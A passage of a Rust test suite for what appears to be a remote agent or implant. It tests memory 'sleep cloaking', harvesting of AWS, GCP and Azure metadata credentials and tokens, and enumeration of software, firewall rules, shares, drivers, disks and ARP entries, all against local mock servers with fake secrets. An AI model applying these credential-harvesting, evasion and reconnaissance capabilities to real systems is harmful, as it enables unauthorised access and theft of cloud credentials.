    let done = crate::runtime::CompletedTask {
        task_id: "deep-ring-task".into(),
        result: pb::TaskResult {
            task_id: "deep-ring-task".into(),
            error_code: pb::SemanticErrorCode::Ok as i32,
            payload: b"deep-cached-secret".to_vec(),
            payload_type: "x".into(),
            result_artifact_id: String::new(),
            completed_at: None,
            detail: String::new(),
        },
    };
    assert!(rt.on_completed(done).is_some());
    let before_state = client.serialize_sleep_state();
    let mut guard = crate::sleepmask::seal_sleep_state(&mut client, &mut rt).expect("seal deep");
    guard.cloak_for_deep_sleep().expect("deep cloak");
    assert!(guard.is_deep_cloaked());
    assert!(guard.sealed_is_cloaked());
    guard.rotate(&mut rt).expect("rotate while deep cloaked");
    assert!(guard.is_deep_cloaked());
    assert!(guard.sealed_is_cloaked());
    guard.uncloak_deep().expect("deep uncloak");
    assert!(!guard.is_deep_cloaked());
    assert!(!guard.sealed_is_cloaked());
    guard.restore(&mut client, &mut rt).expect("restore deep");
    assert_eq!(client.serialize_sleep_state(), before_state);
    assert_eq!(
        rt.cached_payload("deep-ring-task").as_deref(),
        Some(&b"deep-cached-secret"[..])
    );
    drop(guard);
}

fn ext_struct<'a>(st: &'a prost_types::Struct, key: &str) -> &'a prost_types::Struct {
    match bc_field(st, key) {
        prost_types::value::Kind::StructValue(s) => s,
        other => panic!("field {key} is not a struct: {other:?}"),
    }
}

async fn spawn_cloud_meta_test_server(kind: &'static str) -> (String, tokio::task::JoinHandle<()>) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let handle = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else { return };
            tokio::spawn(async move {
                let mut buf = Vec::new();
                let mut tmp = [0u8; 1024];
                loop {
                    match tokio::time::timeout(std::time::Duration::from_secs(2), sock.read(&mut tmp)).await {
                        Ok(Ok(0)) | Err(_) => return,
                        Ok(Ok(n)) => {
                            buf.extend_from_slice(&tmp[..n]);
                            if buf.windows(4).any(|w| w == b"\r\n\r\n") || buf.len() > 16384 {
                                break;
                            }
                        }
                        Ok(Err(_)) => return,
                    }
                }
                let text = String::from_utf8_lossy(&buf).to_string();
                let mut lines = text.split("\r\n");
                let first = lines.next().unwrap_or("");
                let mut parts = first.split_whitespace();
                let method = parts.next().unwrap_or("");
                let raw_path = parts.next().unwrap_or("");
                let path = raw_path.split('?').next().unwrap_or(raw_path);
                let mut headers = std::collections::HashMap::new();
                for line in lines {
                    if line.is_empty() {
                        break;
                    }
                    if let Some((k, v)) = line.split_once(':') {
                        headers.insert(k.trim().to_ascii_lowercase(), v.trim().to_string());
                    }
                }
                let (status, body): (u16, String) = match kind {
                    "aws" => {
                        let token_ok = headers.get("x-aws-ec2-metadata-token").map(|v| v == "aws-rust-token").unwrap_or(false);
                        match (method, path) {
                            ("PUT", "/latest/api/token")
                                if headers.get("x-aws-ec2-metadata-token-ttl-seconds").map(|v| v == "21600").unwrap_or(false) =>
                            {
                                (200, "aws-rust-token".into())
                            }
                            ("GET", "/latest/meta-data/instance-id") if token_ok => (200, "i-rust-cloud".into()),
                            ("GET", "/latest/meta-data/placement/availability-zone") if token_ok => (200, "us-west-2a".into()),
                            ("GET", "/latest/meta-data/iam/security-credentials/") if token_ok => (200, "rust-role\n".into()),
                            ("GET", "/latest/meta-data/iam/security-credentials/rust-role") if token_ok => (
                                200,
                                r#"{"Code":"Success","Type":"AWS-HMAC","AccessKeyId":"ASIA-RUST","SecretAccessKey":"secret-rust","Token":"token-rust","Expiration":"2027-01-02T00:00:00Z"}"#.into(),
                            ),
                            ("PUT", "/latest/api/token") => (400, "bad token request".into()),
                            _ => (401, "missing token".into()),
                        }
                    }
                    "gcp" => {
                        let ok = headers.get("metadata-flavor").map(|v| v == "Google").unwrap_or(false);
                        if !ok {
                            (403, "missing Metadata-Flavor".into())
                        } else {
                            match path {
                                "/computeMetadata/v1/instance/id" => (200, "gcp-rust-instance".into()),
                                "/computeMetadata/v1/instance/zone" => (200, "projects/1/zones/europe-west1-b".into()),
                                "/computeMetadata/v1/instance/service-accounts/default/email" => (200, "rust@example.iam.gserviceaccount.com".into()),
                                "/computeMetadata/v1/instance/service-accounts/default/token" => (
                                    200,
                                    r#"{"access_token":"gcp-rust-token","expires_in":1800,"token_type":"Bearer"}"#.into(),
                                ),
                                _ => (404, "not found".into()),
                            }
                        }
                    }
                    "azure" => {
                        let ok = headers.get("metadata").map(|v| v == "true").unwrap_or(false);
                        if !ok {
                            (400, "missing Metadata".into())
                        } else {
                            match path {
                                "/metadata/instance/compute" => (
                                    200,
                                    r#"{"vmId":"az-rust-vm","name":"rust-vm","location":"eastus","resourceGroupName":"rust-rg","subscriptionId":"rust-sub"}"#.into(),
                                ),
                                "/metadata/identity/oauth2/token" => (
                                    200,
                                    r#"{"access_token":"azure-rust-token","expires_on":"1800000000","expires_in":"3599","token_type":"Bearer","resource":"https://management.azure.com/","refresh_token":"rust-refresh"}"#.into(),
                                ),
                                _ => (404, "not found".into()),
                            }
                        }
                    }
                    "redir" => (302, "moved".into()),
                    _ => (404, "not found".into()),
                };
                let reason = match status {
                    200 => "OK",
                    302 => "Found",
                    400 => "Bad Request",
                    401 => "Unauthorized",
                    403 => "Forbidden",
                    404 => "Not Found",
                    _ => "Error",
                };
                let resp = format!(
                    "HTTP/1.1 {status} {reason}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });
    (format!("http://{}", addr), handle)
}

#[tokio::test]
async fn cloud_metadata_capability_aws_gcp_azure_and_guards() {
    for bad in [
        serde_json::json!({"provider":"digitalocean"}),
        serde_json::json!({"endpoint":"http://example.com"}),
        serde_json::json!({"endpoint":"http://192.168.1.5"}),
        serde_json::json!({"endpoint":"http://127.0.0.1/path"}),
        serde_json::json!({"timeout_ms":10}),
        serde_json::json!({"timeout_ms":10001}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.cloud_metadata", bad.clone()).await.err().expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }

    let (aws_url, aws_handle) = spawn_cloud_meta_test_server("aws").await;
    let st = ext_call(
        "linux.cloud_metadata",
        serde_json::json!({"provider":"aws","endpoint":aws_url,"timeout_ms":2000}),
    )
    .await
    .expect("aws metadata");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "provider"), "aws");
    assert_eq!(ext_str(&st, "instance_id"), "i-rust-cloud");
    assert_eq!(ext_str(&st, "availability_zone"), "us-west-2a");
    assert_eq!(ext_str(&st, "role"), "rust-role");
    assert!(ext_bool(&st, "credentials_present"));
    let creds = ext_struct(&st, "credentials");
    assert_eq!(ext_str(creds, "access_key_id"), "ASIA-RUST");
    assert_eq!(ext_str(creds, "secret_access_key"), "secret-rust");
    assert_eq!(ext_str(creds, "session_token"), "token-rust");
    assert_eq!(ext_str(creds, "token_type"), "AWS-HMAC");
    aws_handle.abort();

    // auto: AWS routes 401/404 on the GCP server, then GCP succeeds.
    let (gcp_url, gcp_handle) = spawn_cloud_meta_test_server("gcp").await;
    let st = ext_call(
        "linux.cloud_metadata",
        serde_json::json!({"provider":"auto","endpoint":gcp_url,"timeout_ms":3000}),
    )
    .await
    .expect("auto gcp metadata");
    assert_eq!(ext_str(&st, "provider"), "gcp");
    assert_eq!(ext_str(&st, "instance_id"), "gcp-rust-instance");
    assert_eq!(ext_str(&st, "zone"), "europe-west1-b");
    assert_eq!(ext_str(&st, "service_account"), "rust@example.iam.gserviceaccount.com");
    let creds = ext_struct(&st, "credentials");
    assert_eq!(ext_str(creds, "access_token"), "gcp-rust-token");
    assert_eq!(ext_num(creds, "expires_in"), 1800.0);
    assert_eq!(ext_str(creds, "token_type"), "Bearer");
    gcp_handle.abort();

    let (az_url, az_handle) = spawn_cloud_meta_test_server("azure").await;
    let st = ext_call(
        "linux.cloud_metadata",
        serde_json::json!({"provider":"azure","endpoint":az_url}),
    )
    .await
    .expect("azure metadata");
    assert_eq!(ext_str(&st, "provider"), "azure");
    assert_eq!(ext_str(&st, "instance_id"), "az-rust-vm");
    assert_eq!(ext_str(&st, "name"), "rust-vm");
    assert_eq!(ext_str(&st, "location"), "eastus");
    assert_eq!(ext_str(&st, "resource_group"), "rust-rg");
    assert_eq!(ext_str(&st, "subscription_id"), "rust-sub");
    let creds = ext_struct(&st, "credentials");
    assert_eq!(ext_str(creds, "access_token"), "azure-rust-token");
    assert_eq!(ext_str(creds, "expires_on"), "1800000000");
    assert_eq!(ext_str(creds, "refresh_token"), "rust-refresh");
    az_handle.abort();

    let (redir_url, redir_handle) = spawn_cloud_meta_test_server("redir").await;
    let err = ext_call("linux.cloud_metadata", serde_json::json!({"provider":"aws","endpoint":redir_url}))
        .await
        .err()
        .expect("redirected metadata accepted");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    redir_handle.abort();

    let (empty_url, empty_handle) = spawn_cloud_meta_test_server("empty").await;
    let err = ext_call("linux.cloud_metadata", serde_json::json!({"provider":"auto","endpoint":empty_url}))
        .await
        .err()
        .expect("auto with no provider succeeded");
    assert_eq!(err.code, pb::SemanticErrorCode::Internal);
    empty_handle.abort();
}

#[tokio::test]
async fn software_enum_parsers_and_capability() {
    use crate::capability::software::{
        finalize_software_packages, parse_apk_installed, parse_dpkg_status, SoftwarePackage,
    };
    let dpkg = r#"Package: bash
Status: install ok installed
Architecture: amd64
Version: 5.2.21-2
Maintainer: Ubuntu Developers <ubuntu-devel-discuss@lists.ubuntu.com>
Description: GNU Bourne Again SHell
 continuation line: ignored

Package: removed-pkg
Status: deinstall ok config-files
Version: 1.0
Architecture: amd64

Package: curl
Status: install ok installed
Architecture: amd64
Version: 8.5.0-2
Maintainer: Ubuntu Developers
"#;
    let pkgs = parse_dpkg_status(dpkg);
    assert_eq!(pkgs.len(), 2);
    assert_eq!(pkgs[0].name, "bash");
    assert_eq!(pkgs[0].version, "5.2.21-2");
    assert!(pkgs[0].publisher.starts_with("Ubuntu Developers"));
    assert_eq!(pkgs[0].arch, "amd64");
    assert_eq!(pkgs[0].source, "dpkg");
    assert_eq!(pkgs[1].name, "curl");

    let apk = "P:alpine-baselayout\nV:3.6.5-r0\nA:x86_64\nm:Natanael Copa <ncopa@alpinelinux.org>\n\nP:busybox\nV:1.36.1-r29\nA:x86_64\n";
    let apk_pkgs = parse_apk_installed(apk);
    assert_eq!(apk_pkgs.len(), 2);
    assert_eq!(apk_pkgs[0].name, "alpine-baselayout");
    assert_eq!(apk_pkgs[0].source, "apk");
    assert_eq!(apk_pkgs[1].version, "1.36.1-r29");

    let mut all = pkgs.clone();
    all.extend(apk_pkgs);
    all.push(pkgs[0].clone());
    let v = finalize_software_packages(
        "linux",
        vec!["dpkg".into(), "apk".into(), "dpkg".into()],
        all,
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["apk", "dpkg"]));
    assert_eq!(v["packages"][0]["name"], "alpine-baselayout");
    assert_eq!(v["packages"][1]["name"], "bash");

    let dedup = finalize_software_packages(
        "linux",
        vec!["x".into()],
        vec![
            SoftwarePackage { name: "a".into(), version: "1".into(), publisher: String::new(), arch: String::new(), source: "x".into() },
            SoftwarePackage { name: "a".into(), version: "1".into(), publisher: String::new(), arch: String::new(), source: "x".into() },
        ],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.software_enum", bad.clone()).await.err().expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.software_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("software_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        assert!(count >= 1.0, "windows software_enum returned no registry packages");
    }
    if cfg!(target_os = "linux") {
        let has_dpkg = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "dpkg")
            }),
            _ => false,
        };
        assert!(has_dpkg, "linux software_enum sources missing dpkg");
    }
}

#[tokio::test]
async fn firewall_enum_parsers_and_capability() {
    use crate::capability::firewall::{
        finalize_firewall_rules, parse_iptables_firewall, parse_nftables_firewall,
        parse_windows_firewall_rule,
    };
    let ufw = "### tuple ### allow tcp 22 0.0.0.0/0 any 10.0.0.0/8 in\n-A ufw-user-input -p tcp --dport 22 -j ACCEPT\n-A ufw-user-input -s 10.0.0.0/8 -p udp --dports 53 -j DROP\n-A ufw-user-output -p tcp --dport 443 -j REJECT\n";
    let rules = parse_iptables_firewall(ufw, "ufw");
    assert_eq!(rules.len(), 3);
    assert_eq!(rules[0].name, "ufw-user-input");
    assert_eq!(rules[0].action, "allow");
    assert_eq!(rules[0].direction, "in");
    assert_eq!(rules[0].protocol, "tcp");
    assert_eq!(rules[0].port, "22");
    assert_eq!(rules[0].remote, "any");
    assert!(rules[0].enabled);
    assert_eq!(rules[0].source, "ufw");
    assert_eq!(rules[1].action, "deny");
    assert_eq!(rules[1].remote, "10.0.0.0/8");
    assert_eq!(rules[2].action, "reject");
    assert_eq!(rules[2].direction, "out");
    assert_eq!(rules[2].port, "443");

    let nft = "# sample\nchain input {\n  tcp dport 80 accept\n  ip saddr 192.168.1.0/24 udp dport 53 drop\n  iif \"eth0\" tcp dport 22 reject\n}\n";
    let nft_rules = parse_nftables_firewall(nft);
    assert_eq!(nft_rules.len(), 3);
    assert_eq!(nft_rules[0].action, "allow");
    assert_eq!(nft_rules[0].protocol, "tcp");
    assert_eq!(nft_rules[0].port, "80");
    assert_eq!(nft_rules[0].source, "nftables");
    assert_eq!(nft_rules[1].action, "deny");
    assert_eq!(nft_rules[1].remote, "192.168.1.0/24");
    assert_eq!(nft_rules[2].action, "reject");
    assert_eq!(nft_rules[2].direction, "in");

    let win = parse_windows_firewall_rule(
        "rule-id-1",
        r"v2.30|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=3389|RemoteAddress=10.0.0.0/8|Name=RDP Lab|App=%%SystemRoot%%\System32\svchost.exe",
    )
    .expect("windows rule");
    assert_eq!(win.name, "RDP Lab");
    assert_eq!(win.action, "allow");
    assert_eq!(win.direction, "in");
    assert_eq!(win.protocol, "tcp");
    assert_eq!(win.port, "3389");
    assert_eq!(win.remote, "10.0.0.0/8");
    assert!(win.enabled);
    assert_eq!(win.source, "windows_firewall");
    let win2 = parse_windows_firewall_rule(
        "rule-id-2",
        "v2.30|Action=Block|Active=FALSE|Dir=Out|Protocol=17|LPort=*|RemoteAddress=*|Name=Blocked DNS",
    )
    .expect("windows rule2");
    assert_eq!(win2.name, "Blocked DNS");
    assert_eq!(win2.action, "deny");
    assert_eq!(win2.direction, "out");
    assert_eq!(win2.protocol, "udp");
    assert_eq!(win2.port, "any");
    assert_eq!(win2.remote, "any");
    assert!(!win2.enabled);
    let win3 = parse_windows_firewall_rule(
        "fallback-name",
        "v2.30|Action=Allow|Dir=In|Protocol=256|Name=|LPort=80,443",
    )
    .expect("windows rule3");
    assert_eq!(win3.name, "fallback-name");
    assert_eq!(win3.protocol, "any");
    assert_eq!(win3.port, "80,443");
    assert!(parse_windows_firewall_rule("x", "garbage-without-fields").is_none());

    let mut all = rules;
    all.extend(nft_rules);
    all.push(win.clone());
    all.push(win2);
    all.push(win.clone());
    let v = finalize_firewall_rules(
        "linux",
        vec!["ufw".into(), "nftables".into(), "ufw".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["nftables", "ufw"]));
    assert_eq!(v["rules"][0]["source"], "nftables");
    assert_eq!(v["rules"][1]["source"], "nftables");
    let dedup = finalize_firewall_rules(
        "windows",
        vec!["windows_firewall".into()],
        vec![win.clone(), win],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.firewall_enum", bad.clone()).await.err().expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.firewall_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("firewall_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        assert!(count >= 1.0, "windows firewall_enum returned no rules");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_firewall")
            }),
            _ => false,
        };
        assert!(has_source, "windows firewall_enum sources missing windows_firewall");
    }
}

#[tokio::test]
async fn share_enum_parsers_and_capability() {
    use crate::capability::share::{finalize_shares, parse_nfs_exports, parse_samba_shares};

    let smb = "# sample samba config\n[global]\n   workgroup = WORKGROUP\n   server string = test\n\n[public]\n   path = /srv/public\n   comment = Public files\n   read only = no\n\n[backup]\n   path = /srv/backup\n   comment = Nightly backup\n   writable = yes\n   available = no\n\n[printers]\n   path = /var/spool/samba\n   printable = yes\n   read only = yes\n";
    let shares = parse_samba_shares(smb);
    assert_eq!(shares.len(), 3);
    assert_eq!(shares[0].name, "public");
    assert_eq!(shares[0].path, "/srv/public");
    assert_eq!(shares[0].comment, "Public files");
    assert_eq!(shares[0].access, "rw");
    assert_eq!(shares[0].share_type, "disk");
    assert_eq!(shares[0].protocol, "smb");
    assert_eq!(shares[0].source, "samba");
    assert!(shares[0].enabled);
    assert_eq!(shares[1].name, "backup");
    assert_eq!(shares[1].access, "rw");
    assert!(!shares[1].enabled);
    assert_eq!(shares[2].name, "printers");
    assert_eq!(shares[2].share_type, "print");
    assert_eq!(shares[2].access, "ro");
    assert!(shares[2].enabled);

    let nfs = "# exported directories\n/srv/export 10.0.0.0/8(rw,sync,no_subtree_check) 192.168.1.5(ro)\n/data *(ro,root_squash)\n";
    let nfs_shares = parse_nfs_exports(nfs);
    assert_eq!(nfs_shares.len(), 3);
    let n0 = &nfs_shares[0];
    assert_eq!(n0.source, "nfs");
    assert_eq!(n0.protocol, "nfs");
    assert_eq!(n0.name, "/srv/export");
    assert_eq!(n0.path, "/srv/export");
    assert_eq!(n0.clients, "10.0.0.0/8");
    assert_eq!(n0.options, "rw,sync,no_subtree_check");
    assert_eq!(n0.access, "rw");
    assert_eq!(n0.share_type, "export");
    assert!(n0.enabled);
    assert_eq!(nfs_shares[1].clients, "192.168.1.5");
    assert_eq!(nfs_shares[1].options, "ro");
    assert_eq!(nfs_shares[1].access, "ro");
    assert_eq!(nfs_shares[2].path, "/data");
    assert_eq!(nfs_shares[2].clients, "*");
    assert_eq!(nfs_shares[2].access, "ro");
    assert_eq!(nfs_shares[2].options, "ro,root_squash");

    let mut all = shares.clone();
    all.extend(nfs_shares.clone());
    all.push(nfs_shares[0].clone());
    let v = finalize_shares(
        "linux",
        vec!["samba".into(), "nfs".into(), "samba".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["nfs", "samba"]));
    assert_eq!(v["shares"][0]["source"], "nfs");
    assert_eq!(v["shares"][1]["source"], "nfs");
    assert_eq!(v["shares"][2]["source"], "nfs");
    assert_eq!(v["shares"][0]["name"], "/data");
    assert_eq!(v["shares"][1]["name"], "/srv/export");
    assert_eq!(v["shares"][2]["name"], "/srv/export");
    let dedup = finalize_shares(
        "windows",
        vec!["samba".into()],
        vec![shares[0].clone(), shares[0].clone()],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.share_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.share_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("share_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        assert!(count >= 1.0, "windows share_enum returned no shares");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_smb")
            }),
            _ => false,
        };
        assert!(has_source, "windows share_enum sources missing windows_smb");
    }
}

#[tokio::test]
async fn driver_enum_parsers_and_capability() {
    use crate::capability::driver::{finalize_drivers, parse_proc_modules};

    let proc_modules = "snd_hda_intel 614400 3 snd_hda_codec_hdmi,snd_hda_intel Live 0x0000000000000000\nbinfmt_misc 24576 1 - Loading 0x0000000000000000\nmalformed line\n";
    let mods = parse_proc_modules(proc_modules);
    assert_eq!(mods.len(), 2);
    assert_eq!(mods[0].name, "snd_hda_intel");
    assert_eq!(mods[0].source, "proc_modules");
    assert_eq!(mods[0].size_bytes, 614400);
    assert_eq!(mods[0].refcount, 3);
    assert_eq!(mods[0].deps, "snd_hda_codec_hdmi,snd_hda_intel");
    assert_eq!(mods[0].state, "Live");
    assert_eq!(mods[0].kind, "module");
    assert!(mods[0].display_name.is_empty());
    assert!(mods[0].image_path.is_empty());
    assert_eq!(mods[1].name, "binfmt_misc");
    assert_eq!(mods[1].size_bytes, 24576);
    assert_eq!(mods[1].refcount, 1);
    assert_eq!(mods[1].deps, "");
    assert_eq!(mods[1].state, "Loading");

    let win = crate::capability::driver::DriverEntry {
        name: "WdFilter".into(),
        source: "windows_drivers".into(),
        display_name: "Windows Defender Mini-Filter Driver".into(),
        image_path: r"\SystemRoot\system32\drivers\WdFilter.sys".into(),
        kind: "kernel".into(),
        size_bytes: 0,
        refcount: 0,
        deps: String::new(),
        state: String::new(),
    };
    let mut all = mods.clone();
    all.push(win.clone());
    all.push(win.clone());
    let v = finalize_drivers(
        "linux",
        vec!["proc_modules".into(), "windows_drivers".into(), "proc_modules".into()],
        all,
        2,
    );
    assert_eq!(v["count"], 2);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_modules", "windows_drivers"]));
    assert_eq!(v["drivers"][0]["source"], "proc_modules");
    assert_eq!(v["drivers"][0]["name"], "binfmt_misc");
    assert_eq!(v["drivers"][1]["name"], "snd_hda_intel");
    assert_eq!(v["drivers"][1]["type"], "module");
    let dedup = finalize_drivers(
        "windows",
        vec!["windows_drivers".into()],
        vec![win.clone(), win],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    assert_eq!(dedup["drivers"][0]["type"], "kernel");
    assert_eq!(dedup["drivers"][0]["display_name"], "Windows Defender Mini-Filter Driver");

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.driver_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.driver_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("driver_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        assert!(count >= 1.0, "windows driver_enum returned no drivers");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_drivers")
            }),
            _ => false,
        };
        assert!(has_source, "windows driver_enum sources missing windows_drivers");
    }
}

#[tokio::test]
async fn disk_enum_parsers_and_capability() {
    use crate::capability::disk::{
        finalize_disks, parse_proc_mounts, parse_proc_partitions, DiskEntry,
    };

    let mounts = "sysfs /sys sysfs rw,nosuid,nodev,noexec,relatime 0 0\n/dev/sda1 / ext4 rw,relatime 0 0\ntmpfs /tmp tmpfs ro,nosuid 0 0\nserver:/export /mnt/nfs nfs4 rw,vers=4.2 0 0\n/dev/sdb1 /mnt/data\\040disk ext4 rw 0 0\n";
    let m = parse_proc_mounts(mounts);
    assert_eq!(m.len(), 5);
    assert_eq!(m[0].name, "sysfs");
    assert_eq!(m[0].mount_point, "/sys");
    assert_eq!(m[0].filesystem, "sysfs");
    assert_eq!(m[0].kind, "mount");
    assert_eq!(m[0].source, "proc_mounts");
    assert!(!m[0].read_only);
    assert!(!m[0].remote);
    assert_eq!(m[1].name, "/dev/sda1");
    assert_eq!(m[1].mount_point, "/");
    assert_eq!(m[1].filesystem, "ext4");
    assert_eq!(m[2].name, "tmpfs");
    assert!(m[2].read_only);
    assert_eq!(m[3].mount_point, "/mnt/nfs");
    assert_eq!(m[3].filesystem, "nfs4");
    assert!(m[3].remote);
    assert_eq!(m[4].mount_point, "/mnt/data disk");
    assert_eq!(m[4].name, "/dev/sdb1");

    let parts = "major minor  #blocks  name\n\n   8        0  976762584 sda\n   8        1  976761560 sda1\n 259        0  976762584 nvme0n1\n";
    let p = parse_proc_partitions(parts);
    assert_eq!(p.len(), 3);
    assert_eq!(p[0].name, "sda");
    assert_eq!(p[0].kind, "partition");
    assert_eq!(p[0].source, "proc_partitions");
    assert!(p[0].mount_point.is_empty());
    assert_eq!(p[1].name, "sda1");
    assert_eq!(p[2].name, "nvme0n1");

    let win = DiskEntry {
        name: "C:".into(),
        source: "windows_drives".into(),
        mount_point: "C:\\".into(),
        filesystem: "NTFS".into(),
        kind: "fixed".into(),
        options: String::new(),
        read_only: false,
        remote: false,
    };
    let mut all = m.clone();
    all.extend(p.clone());
    all.push(win.clone());
    all.push(win.clone());
    let v = finalize_disks(
        "linux",
        vec!["proc_mounts".into(), "proc_partitions".into(), "proc_mounts".into()],
        all,
        3,
    );
    assert_eq!(v["count"], 3);
    assert_eq!(v["truncated"], true);
    assert_eq!(v["sources"], serde_json::json!(["proc_mounts", "proc_partitions"]));
    let dedup = finalize_disks(
        "windows",
        vec!["windows_drives".into()],
        vec![win.clone(), win],
        10,
    );
    assert_eq!(dedup["count"], 1);
    assert_eq!(dedup["truncated"], false);
    assert_eq!(dedup["disks"][0]["name"], "C:");
    assert_eq!(dedup["disks"][0]["type"], "fixed");
    assert_eq!(dedup["disks"][0]["filesystem"], "NTFS");

    for bad in [
        serde_json::json!({"max_items":0}),
        serde_json::json!({"max_items":513}),
        serde_json::json!({"max_items":"many"}),
        serde_json::json!({"unknown":true}),
    ] {
        let err = ext_call("linux.disk_enum", bad.clone())
            .await
            .err()
            .expect("invalid params accepted");
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams, "params={bad}");
    }
    let st = ext_call("linux.disk_enum", serde_json::json!({"max_items":4}))
        .await
        .expect("disk_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), std::env::consts::OS);
    let count = ext_num(&st, "count");
    assert!(count <= 4.0, "count={count}");
    if cfg!(windows) {
        assert!(count >= 1.0, "windows disk_enum returned no drives");
        let has_source = match bc_field(&st, "sources") {
            prost_types::value::Kind::ListValue(list) => list.values.iter().any(|v| {
                matches!(v.kind.as_ref(), Some(prost_types::value::Kind::StringValue(s)) if s == "windows_drives")
            }),
            _ => false,
        };
        assert!(has_source, "windows disk_enum sources missing windows_drives");
    }
}

#[tokio::test]
async fn arp_enum_parsers_and_capability() {
    use crate::capability::arp::{
        finalize_arp, parse_proc_arp, parse_windows_arp_buffer, ArpEntry,
    };

    let proc_arp = "IP address       HW type     Flags       HW address            Mask     Device\n172.28.96.1      0x1         0x2         00:15:5D:35:D0:1C     *        eth0\n10.0.0.9         0x1         0x0         00:00:00:00:00:00     *        eth1\n";
    let entries = parse_proc_arp(proc_arp);
    assert_eq!(entries.len(), 2);
    assert_eq!(entries[0].ip, "172.28.96.1");
    assert_eq!(entries[0].mac, "00:15:5d:35:d0:1c");
    assert_eq!(entries[0].interface, "eth0");
    assert_eq!(entries[0].state, "reachable");
    assert_eq!(entries[0].source, "proc_arp");
    assert_eq!(entries[1].ip, "10.0.0.9");
    assert_eq!(entries[1].state, "incomplete");
    assert_eq!(entries[1].interface, "eth1");

    // Synthetic GetIpNetTable buffer: 2 MIB_IPNETROW entries (24 bytes each).
    let mut win_buf = Vec::new();
    win_buf.extend_from_slice(&2u32.to_le_bytes());
    let mut push_row = |if_index: u32, mac: &[u8], ip_u32: u32, kind: u32| {
        win_buf.extend_from_slice(&if_index.to_le_bytes());
        win_buf.extend_from_slice(&(mac.len() as u32).to_le_bytes());
        let mut phys = [0u8; 8];
        phys[..mac.len()].copy_from_slice(mac);
        win_buf.extend_from_slice(&phys);
        win_buf.extend_from_slice(&ip_u32.to_le_bytes());
